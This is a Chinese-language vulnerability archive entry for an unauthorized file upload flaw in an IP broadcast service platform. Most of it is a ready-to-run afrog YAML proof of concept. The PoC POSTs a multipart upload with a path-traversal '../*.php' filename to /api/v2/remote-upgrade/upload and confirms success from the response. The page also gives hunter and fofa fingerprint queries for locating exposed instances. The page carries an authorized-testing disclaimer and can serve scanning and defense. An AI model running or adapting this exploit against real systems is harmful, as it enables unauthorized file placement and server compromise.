---
title: 'itc-remote-upgrade-fileupload: IP 广播服务平台未授权文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: itc-remote-upgrade-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/itc-remote-upgrade-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/rUrikNsfSluMdp1KecdWgKbWqyNuTNttiQoqbAq27FjzLtmNvot4DI-M3r1gYuefsFv9uh7NLE19dmov7uog4WV6mk1kcQZCWDM8o-7cjylHQey3pb8ZfBDehZ9Yh0THUEOsXiglLz6IXQ
references:
- https://github.com/adysec/POC/blob/main/wpoc/IP%E7%BD%91%E7%BB%9C%E5%B9%BF%E6%92%AD%E6%9C%8D%E5%8A%A1%E5%B9%B3%E5%8F%B0/IP%E7%BD%91%E7%BB%9C%E5%B9%BF%E6%92%AD%E6%9C%8D%E5%8A%A1%E5%B9%B3%E5%8F%B0upload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_45790890/article/details/142079062
- https://cn-sec.com/archives/3444303.html
- https://www.gitlink.org.cn/dnrops/wy876_POC
---

# itc-remote-upgrade-fileupload: IP 广播服务平台未授权文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rUrikNsfSluMdp1KecdWgKbWqyNuTNttiQoqbAq27FjzLtmNvot4DI-M3r1gYuefsFv9uh7NLE19dmov7uog4WV6mk1kcQZCWDM8o-7cjylHQey3pb8ZfBDehZ9Yh0THUEOsXiglLz6IXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：itc-remote-upgrade-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

hunter: web.icon=="9091011a03bffd9898d79fc589a2c65d"fofa: icon_hash="-568806419"

## PoC

```yaml
id: itc-remote-upgrade-fileupload

info:
  name: IP 广播服务平台未授权文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    hunter: web.icon=="9091011a03bffd9898d79fc589a2c65d"
    fofa: icon_hash="-568806419"
  reference:
    - https://mp.weixin.qq.com/s/IlYncItSFMGiX_3ozegHVA
  tags: itc,fileupload
  created: 2024/08/10

set:
  filename: randomLowercase(6)
  randstr: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /api/v2/remote-upgrade/upload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../{{filename}}.php\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{randstr}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"relative_path":') && response.body.bcontains(bytes('"name":"' + string(filename) + '.php"'))
expression: r0()
```

独立文件：[`pocs/2025/2025_itc-remote-upgrade-fileupload-ip-广播服务平台未授权文件上传漏洞.yaml`](../../pocs/2025/2025_itc-remote-upgrade-fileupload-ip-广播服务平台未授权文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/itc-remote-upgrade-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/IP%E7%BD%91%E7%BB%9C%E5%B9%BF%E6%92%AD%E6%9C%8D%E5%8A%A1%E5%B9%B3%E5%8F%B0/IP%E7%BD%91%E7%BB%9C%E5%B9%BF%E6%92%AD%E6%9C%8D%E5%8A%A1%E5%B9%B3%E5%8F%B0upload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_45790890/article/details/142079062
- https://cn-sec.com/archives/3444303.html
- https://www.gitlink.org.cn/dnrops/wy876_POC
